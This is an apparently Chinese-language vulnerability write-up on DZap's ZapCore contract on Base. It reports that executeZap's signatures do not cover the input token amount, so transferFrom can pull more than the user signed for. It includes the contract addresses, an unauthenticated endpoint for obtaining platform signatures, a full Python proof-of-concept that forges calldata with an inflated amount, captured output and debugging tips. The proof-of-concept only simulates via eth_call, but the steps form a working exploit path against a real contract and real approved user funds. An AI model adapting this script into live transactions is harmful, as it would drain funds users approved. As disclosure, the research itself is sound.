# DZap ZapCore：executeZap 的用户意图签名域不含 _inputTokens.amount

## 结论

`executeZap` 把校验拆成两道：

1. 平台验签 `_zapVerificationSignature` → `_handleZapVerification`，域类型串
   `DZapSignedZapData(bytes32 txId,address user,uint256 nonce,uint256 deadline,bytes32 zapDataHash,bytes32 feeDataHash)`（6 字段）
2. 用户意图 `_userIntentSignature` → `_handleGaslessVerification`，域类型串
   `DZapGaslessZapData(bytes32 txId,address user,address dustReceiver,uint256 nonce,uint256 deadline,bytes32 zapDataHash,bytes32 feeDataHash,bytes32 executorFeeDataHash,bytes32 crosschainDataHash,bytes32 sweepDataHash)`（10 字段）

两道签名**都不覆盖 `_inputTokens`**（token 地址 + amount + permit），而签名通过后由
`LibAsset.depositBatch(permit2, _user, _inputTokens)` 直接 `transferFrom` 从用户身上拉币。

即：同一对合法双签之下，只改 `_inputTokens[0].amount`，执行流仍被接受并把放大后的值一路带到 `transferFrom`。
用户钱包里看到并签下的 10 个字段中没有任何金额，实际被拉走的数量可以完全不一致。

- 成立：签名不约束 amount。
- 上限：受用户对 ZapCore 的 ERC20 / Permit2 allowance 与余额约束。
- 未证明：不能凭空多拉（余额或授权不足会回滚）；未做链上 Approval 日志的量化。

## 关键源码（Sourcify 归档）

```solidity
// DZapZapCore.sol:127
function executeZap(
    bytes32 _transactionId, bytes calldata _crosschainData,
    bytes calldata _zapVerificationSignature, bytes calldata _userIntentSignature,
    uint256 _zapDeadline, uint256 _userIntentDeadline,
    address _user, address _dustReceiver,
    InputErc20Tokens[] calldata _inputTokens,   // ← 不在任何签名域内
    FeeConfig calldata _feeConfig, TokenInfo[] calldata _executorFeeInfo,
    ZapData[] calldata _zapData, address[] calldata _sweepDust
) external payable nonReentrant whenNotPaused refundExcessNative(_dustReceiver) {
    bytes32 zapDataHash = keccak256(abi.encode(_zapData));
    bytes32 feeDataHash = keccak256(abi.encode(_feeConfig));

    _handleZapVerification(_transactionId, zapDataHash, feeDataHash, _user, _zapDeadline, _zapVerificationSignature);

    _handleGaslessVerification(              // 10 字段，无 _inputTokens
        _transactionId, zapDataHash, feeDataHash,
        keccak256(abi.encode(_executorFeeInfo)), keccak256(_crosschainData),
        keccak256(abi.encode(_sweepDust)),
        _user, _dustReceiver, _userIntentDeadline, _userIntentSignature);

    LibAsset.depositBatch(permit2, _user, _inputTokens);   // ← 第 163 行：签名后才用，无交叉校验

    _handleZap(_zapData, _user);
    _processFee(_feeConfig);
    _transferExecutorFees(_executorFeeInfo);
    _handleSweepTokens(_sweepDust, _dustReceiver);
}

// LibAsset.sol:151
function depositErc20(address _permit2, address _user, address _token, uint256 _amount, bytes calldata _permit) internal {
    (PermitType permitType, bytes memory data) = abi.decode(_permit, (PermitType, bytes));
    if (permitType == PermitType.PERMIT2_WITNESS_TRANSFER) {
        LibPermit.permit2WitnessTransferFrom(_permit2, _user, address(this), _token, _amount, data);
    } else if (permitType == PermitType.PERMIT) {
        if (data.length != 0) LibPermit.eip2612Permit(_user, address(this), _token, _amount, data);
        transferFromERC20(_token, _user, address(this), _amount);   // ← amount 原样使用
    } else if (permitType == PermitType.PERMIT2_APPROVE) {
        LibPermit.permit2ApproveAndTransfer(_permit2, _user, address(this), uint160(_amount), data);
    } else { revert InvalidPermitType(); }
}

enum PermitType { PERMIT, PERMIT2_APPROVE, PERMIT2_WITNESS_TRANSFER, BATCH_PERMIT2_WITNESS_TRANSFER }
struct InputErc20Tokens { address token; uint256 amount; bytes permit; }
```

对比 `executeZapWithWitness`：那条路径把金额放进 Permit2 witness（`TokenPermissions(address token,uint256 amount)`），
由 Permit2 在链上强制校验，**不存在该缺口**。缺口只在 `executeZap` 的 `_inputTokens` 分支。

## 入口关系（易错点）

`POST https://zap.dzap.io/v1/buildTx` 返回的 calldata selector 是 **`0xe10ea0d7` = `zap(...)`（9 参）**，
与源码里的 `zap(bytes32,bytes,bytes,uint256,address,InputErc20Tokens[],FeeConfig,TokenInfo[],ZapData[],address[])` 对应。
**它不是 `executeZap`。** 而实际存在签名缺口的是 `executeZap`（**`0xed7a92c1`**，13 参）。

两者共用同一个 `DZapSignedZapData` 类型串与同一个 `_DOMAIN_SEPARATOR`，所以 buildTx 拿到的那份平台签名
可以直接搬到 executeZap 的同 txId/txid 上使用（这也是能把攻击拼起来的原因）。

- `zap` = `0xe10ea0d7`（9 参，`_user = msg.sender`）
- `executeZap` = `0xed7a92c1`（13 参）
- `executeZapWithWitness` = `0x1374f9ca`

## 复现脚本

`dzap_executezap_amount_gap.py`（Python3 + pycryptodome，全程只读 eth_call，零广播）：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DZap ZapCore：executeZap 的用户意图签名域不含 _inputTokens.amount —— 只读复现

结论：同一对（平台 zapVerificationSignature + 自签 DZapGaslessZapData）在
      _inputTokens[0].amount 从 1000 改成 10^30 后，执行流仍被接受并走到
      transferFrom(amount=10^30)。

★全程只读 eth_call，不广播任何交易、不触碰任何第三方资金★。
stateOverride 仅给「假 token / 真 router」换探针代码，不覆盖 zapVerifier/nonce/Permit2，
因此签名校验真实生效。

依赖：python3 + pycryptodome（keccak）；★必须直连、禁用代理★。
"""
import json, os, urllib.request
from Crypto.Hash import keccak

P  = 2**256 - 2**32 - 977
N  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8

def keccak256(b):
    k = keccak.new(digest_bits=256); k.update(b); return k.digest()

def _inv(a, m): return pow(a, m - 2, m)

def _add(p1, p2):
    if p1 is None: return p2
    if p2 is None: return p1
    x1, y1 = p1; x2, y2 = p2
    if x1 == x2 and (y1 + y2) % P == 0: return None
    if p1 == p2: lam = (3 * x1 * x1) * _inv(2 * y1, P) % P
    else:        lam = (y2 - y1) * _inv(x2 - x1, P) % P
    x3 = (lam * lam - x1 - x2) % P
    return (x3, (lam * (x1 - x3) - y1) % P)

def _mul(k, pt):
    r = None; q = pt
    while k:
        if k & 1: r = _add(r, q)
        q = _add(q, q); k >>= 1
    return r

def pubaddr(priv):
    q = _mul(priv % N, (GX, GY))
    return keccak256(q[0].to_bytes(32, "big") + q[1].to_bytes(32, "big"))[12:]

def sign(priv, digest, k=None):
    e = int.from_bytes(digest, "big") % N
    if k is None:
        k = int.from_bytes(keccak256(priv.to_bytes(32, "big") + digest), "big") % N or 1
    r_pt = _mul(k, (GX, GY)); r = r_pt[0] % N
    s = _inv(k, N) * (e + r * (priv % N)) % N
    recid = (r_pt[1] & 1) | (2 if r_pt[0] >= N else 0)
    if s > N // 2: s = N - s; recid ^= 1
    return r.to_bytes(32, "big") + s.to_bytes(32, "big") + bytes([27 + recid])

def ecrecover(digest, sig):
    if len(sig) != 65: return None
    r = int.from_bytes(sig[0:32], "big"); s = int.from_bytes(sig[32:64], "big")
    v = sig[64]; recid = v - 27 if v >= 27 else v
    if not (1 <= r < N and 1 <= s < N) or recid not in (0, 1): return None
    x = r + (recid // 2) * N
    if x >= P: return None
    alpha = (pow(x, 3, P) + 7) % P
    beta = pow(alpha, (P + 1) // 4, P)
    if beta % 2 != recid % 2: beta = P - beta
    e = int.from_bytes(digest, "big")
    q = _mul(_inv(r, N) % N, _add(_mul(s % N, (x, beta)), _mul((N - e % N) % N, (GX, GY))))
    if q is None: return None
    return keccak256(q[0].to_bytes(32, "big") + q[1].to_bytes(32, "big"))[12:]

# ---- 最小 ABI 编码 ----
def u(x):  return int(x).to_bytes(32, "big")
def addr(a):
    if a.startswith("0x"): a = a[2:]
    return bytes.fromhex(a).rjust(32, b"\0")
def byt(b):
    if isinstance(b, str): b = bytes.fromhex(b[2:] if b.startswith("0x") else b)
    return u(len(b)) + b + b"\0" * ((32 - len(b) % 32) % 32)

class Dyn:
    def __init__(self, payload): self.payload = payload

def encode_head(items):
    n = len(items); head, tail, base = b"", b"", n * 32
    for it in items:
        if isinstance(it, Dyn):
            head += u(base + len(tail)); tail += it.payload
        else:
            head += it
    return head + tail

def inp_erc20_tokens(lst):
    elems = [encode_head([addr(t), u(amount), Dyn(byt(permit))]) for t, amount, permit in lst]
    out, off = u(len(elems)), len(elems) * 32
    for e in elems:
        out += u(off); off += len(e)
    return out + b"".join(elems)

# ---- 网络 ----
ZAP  = "0xCE2541ce645A1B232fF2fead53dcD9f369E86bA4"      # Base 8453 DZapZapCore
RPCS = ["https://base.drpc.org", "https://1rpc.io/base", "https://base-rpc.publicnode.com"]
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

def http_post(url, payload, headers=None, timeout=30):
    req = urllib.request.Request(url, data=json.dumps(payload).encode(), method="POST")
    req.add_header("Content-Type", "application/json"); req.add_header("User-Agent", UA)
    for k, v in (headers or {}).items(): req.add_header(k, v)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # ★禁代理★
    with opener.open(req, timeout=timeout) as r:
        return json.loads(r.read().decode())

def rpc(method, params, idx=0):
    last = None
    for k in range(len(RPCS)):
        try:
            return http_post(RPCS[(idx + k) % len(RPCS)],
                             {"jsonrpc": "2.0", "id": 1, "method": method, "params": params})
        except Exception as e:
            last = e
    raise RuntimeError("all RPC failed: %r" % (last,))

# ---- 1) 零鉴权取平台真签 ----
def buildtx(me):
    body = {"srcChainId": 8453, "destChainId": 8453, "account": me,
            "srcToken": "0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee",
            "destToken": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
            "amount": "1000000000000", "slippage": 1,
            "recipient": me, "refundee": me, "estimateGas": False, "gasless": True}
    d = http_post("https://zap.dzap.io/v1/buildTx", body,
                  headers={"Origin": "https://app.dzap.io", "Referer": "https://app.dzap.io/"})
    if d.get("status") != "success":
        raise RuntimeError("buildTx failed: %s" % json.dumps(d)[:400])
    return d["data"]["steps"][0]["data"]

def decode_zap_segments(call_data):
    """解 buildTx 出的 zap(...)（0xe10ea0d7，9 静态槽 + 尾部），抽出各段原文与平台签名。"""
    raw = bytes.fromhex(call_data[2:] if call_data.startswith("0x") else call_data)
    sel, body = raw[:4], raw[4:]
    W = lambda i: int.from_bytes(body[i * 32:(i + 1) * 32], "big")
    def seg(off):
        ln = int.from_bytes(body[off:off + 32], "big"); return body[off + 32:off + 32 + ln]
    txid = body[0:32]; zsig = seg(W(2)); deadline = W(3)
    dust = "0x" + body[4 * 32 + 12:5 * 32].hex()
    f_seg, z_seg, s_seg = W(6), W(7), W(8)
    zap_seg = body[z_seg:W(8)]; fee_seg = body[f_seg:W(7)]; sweep_seg = body[s_seg:]
    elem_off = int.from_bytes(zap_seg[32:64], "big")
    call_to = "0x" + zap_seg[32 + elem_off + 12:32 + elem_off + 32].hex()
    return {"selector": "0x" + sel.hex(), "txid": txid, "zsig": zsig, "deadline": deadline,
            "dust": dust, "zapSeg": zap_seg, "feeSeg": fee_seg, "sweepSeg": sweep_seg,
            "callTo": call_to}

# ---- 2) 组 executeZap(0xed7a92c1) ----
T_ZAP = keccak256(b"DZapSignedZapData(bytes32 txId,address user,uint256 nonce,uint256 deadline,"
                  b"bytes32 zapDataHash,bytes32 feeDataHash)")
T_GASLESS = keccak256(b"DZapGaslessZapData(bytes32 txId,address user,address dustReceiver,uint256 nonce,"
                      b"uint256 deadline,bytes32 zapDataHash,bytes32 feeDataHash,bytes32 executorFeeDataHash,"
                      b"bytes32 crosschainDataHash,bytes32 sweepDataHash)")
DOMAIN_SEPARATOR = bytes.fromhex("7aadab6ae117e00e2bd369d3ac4be8caa72ff6bcc6220f31a6908444c679efaa")
VERIFIER_EXPECT  = "0x92e5d0beef9793c49051481630db2392fed55c89"

def build_execute_zap(pz, me, amount, gasless_nonce, fake_token):
    zdh = keccak256(u(32) + pz["zapSeg"])      # abi.encode(ZapData[])
    fdh = keccak256(u(32) + pz["feeSeg"])      # abi.encode(FeeConfig)
    efh = keccak256(u(32) + u(0))              # abi.encode(TokenInfo[] = []): head(0x20)+len(0)
    ch  = keccak256(b"")                       # keccak256(_crosschainData="")
    swh = keccak256(u(32) + pz["sweepSeg"])    # ★abi.encode(address[]) 必须带 0x20 偏移前缀
    msg = keccak256(T_GASLESS + pz["txid"] + addr(me) + addr(me) + u(gasless_nonce)
                    + u(pz["deadline"]) + zdh + fdh + efh + ch + swh)
    intent_sig = sign(PRIV, keccak256(b"\x19\x01" + DOMAIN_SEPARATOR + msg))

    permit_empty = encode_head([u(0), Dyn(byt(b""))])   # PermitType.PERMIT + 空 data → 直走 transferFrom
    inputs = inp_erc20_tokens([(fake_token, amount, permit_empty)])
    items = [pz["txid"], Dyn(byt(b"")), Dyn(byt(pz["zsig"])), Dyn(byt(intent_sig)),
             u(pz["deadline"]), u(pz["deadline"]), addr(me), addr(me),
             Dyn(inputs), Dyn(pz["feeSeg"]),
             Dyn(u(0)),                          # TokenInfo[] 空数组：段内只放 len=0 一个槽
             Dyn(pz["zapSeg"]), Dyn(pz["sweepSeg"])]
    return "0xed7a92c1" + encode_head(items).hex()

def probe(pz, me, amount):
    cd = build_execute_zap(pz, me, amount, 1, FAKE_TOKEN)
    ov = {FAKE_TOKEN: {"code": FAKE_CODE}, pz["callTo"]: {"code": OK_CODE}}
    r = rpc("eth_call", [{"from": me, "to": ZAP, "data": cd, "gas": "0x5f5e100"}, "latest", ov])
    data = r.get("error", {}).get("data")
    return (int(data[2:66], 16) if isinstance(data, str) and len(data) >= 66 else None), r

# 假 token runtime: CALLDATALOAD(0x44) → MSTORE → REVERT，把 transferFrom 的 amount 形参原样回显
FAKE_TOKEN = "0x000000000000000000000000000000000000f00d"
FAKE_CODE  = "0x60443560005260206000fd"
OK_CODE    = "0x600160005260206000f3"      # return 1

if __name__ == "__main__":
    PRIV = int(os.environ.get("DZAP_PK") or int.from_bytes(os.urandom(32), "big") % N)
    ME = "0x" + pubaddr(PRIV).hex()
    print("[*] 本地临时地址（仅扮演 executor/提交方，私钥不落库）:", ME)
    st = buildtx(ME)
    print("[1] buildTx callTo=%s selector=%s calldata=%dB"
          % (st["callTo"], st["callData"][:10], len(st["callData"])))
    pz = decode_zap_segments(st["callData"])
    print("    txid=%s zapDeadline=%s dustReceiver=%s" % (pz["txid"].hex(), pz["deadline"], pz["dust"]))
    print("    zapVerificationSignature=%s" % pz["zsig"].hex())
    mh = keccak256(T_ZAP + pz["txid"] + addr(ME) + u(0) + u(pz["deadline"])
                   + keccak256(u(32) + pz["zapSeg"]) + keccak256(u(32) + pz["feeSeg"]))
    rec = "0x" + ecrecover(keccak256(b"\x19\x01" + DOMAIN_SEPARATOR + mh), pz["zsig"]).hex()
    print("[2] recover(zsig,nonce=0)=%s  expect zapVerifier=%s  match=%s"
          % (rec, VERIFIER_EXPECT, rec == VERIFIER_EXPECT))
    a, _ = probe(pz, ME, 1000)
    b, _ = probe(pz, ME, 10**30)
    print("[3] amount=1000   -> revert_data decoded = %s" % a)
    print("[4] amount=10^30  -> revert_data decoded = %s" % b)
    print("    判据 A==1000: %s   B==1e30: %s" % (a == 1000, b == 10**30))
    d = rpc("eth_call", [{"from": ME, "to": ZAP,
                          "data": build_execute_zap(pz, ME, 1000, 99, FAKE_TOKEN), "gas": "0x5f5e100"},
                         "latest", {FAKE_TOKEN: {"code": FAKE_CODE}, pz["callTo"]: {"code": OK_CODE}}])
    print("[5] 阴性对照（错的 gasless nonce=99）-> %s %s"
          % (d.get("error", {}).get("data"), d.get("error", {}).get("message")))
    print("    0xca31867a = UnauthorizedSigner() => 签名校验真实生效")
```

## 实测输出

```
[*] 本地临时地址（仅扮演 executor/提交方，私钥不落库）: 0x3ceecc8b...
[1] buildTx callTo=0xCE2541ce645A1B232fF2fead53dcD9f369E86bA4 selector=0xe10ea0d7 calldata=7498B
    txid=334365652d633841442d3137393434393836353430303300...
    zapVerificationSignature=ecd52a304eb288ed9b3b44b33c507a7c2fa994ed5b8f0740b7dd209794a5713257...
[2] recover(zsig,nonce=0)=0x92e5d0beef9793c49051481630db2392fed55c89  expect ... match=True
[3] amount=1000      -> revert_data decoded = 1000
[4] amount=10^30     -> revert_data decoded = 1000000000000000000000000000000
    判据 A==1000: True   B==1e30: True
[5] 阴性对照（错的 gasless nonce=99）-> 0xca31867a execution reverted
    0xca31867a = UnauthorizedSigner()  => 签名校验真实生效，步骤 3/4 的成功不是绕过校验
```

步骤 3 与 4 的 calldata **除 `_inputTokens[0].amount` 外逐字节相同**（含两份签名）。
回滚数据来自假 token runtime `0x60443560005260206000fd`：它把自身 calldata 的 `0x44` 槽
（`transferFrom(address,address,uint256)` 的 amount 形参）原样回显，即"实际去拉多少币"。

## 判据与证伪条件

- 成立：A 解出 1000 且 B 解出 1e30，两者除 amount 外字节一致；阴性对照返回 `UnauthorizedSigner()`。
- 证伪：若 amount 受签名约束，B 应在 amount 变更处回滚，并给出签名类错误（`0xca31867a`），
  而不会把 10^30 原样回显。

## 常见失败原因

1. 走了代理 → TLS 失败或被边缘改写，全部 None（本项目最高频假阴性，务必 `--noproxy '*'`）。
2. `sweepDataHash` 少写 `0x20` 偏移前缀 → 返回 `0xca31867a` 或空，常被误判成"签名不对"。
3. `_executorFeeInfo` 空数组写成两层 `abi.encode([])` → 多出 32 字节，整段偏移错位。
4. 把 buildTx 的 `0xe10ea0d7` 当成 `executeZap` 直接发 → 参数个数不符，revert 且无 data。
5. deadline 过期 → `SigDeadlineExpired()`；nonce 与链上 `nonce[user]` 不一致 → `UnauthorizedSigner()`。

## 信任根与关联

- `zapVerifier()` = `0x92e5d0beef9793c49051481630db2392fed55c89`，链上 `eth_getCode` 为 `0x`（裸 EOA，零字节），
  即平台侧签名权收敛到单把普通私钥。
- 域分隔符（Base 8453）：`0x7aadab6ae117e00e2bd369d3ac4be8caa72ff6bcc6220f31a6908444c679efaa`，
  域为 `EIP712Domain(string name,string version,uint256 chainId,address verifyingContract,bytes32 salt)`，
  name=`DZapVerifier`、version=`1`。用 `ecrecover == zapVerifier()` 自校验即可确认没抄错。
- 相关：同产品 `zap()`/`DZapSignedZapData` 路径签名绑 `msg.sender`，不可跨地址重放；
  但 `executeZap` 走 `_user` 入参 + 用户意图签名，用户需先对 ZapCore 授权，这正是本条的利用前提。
- `buildTx` 对任意 `account` 签发 `zapVerificationSignature`，无需任何鉴权 / API key。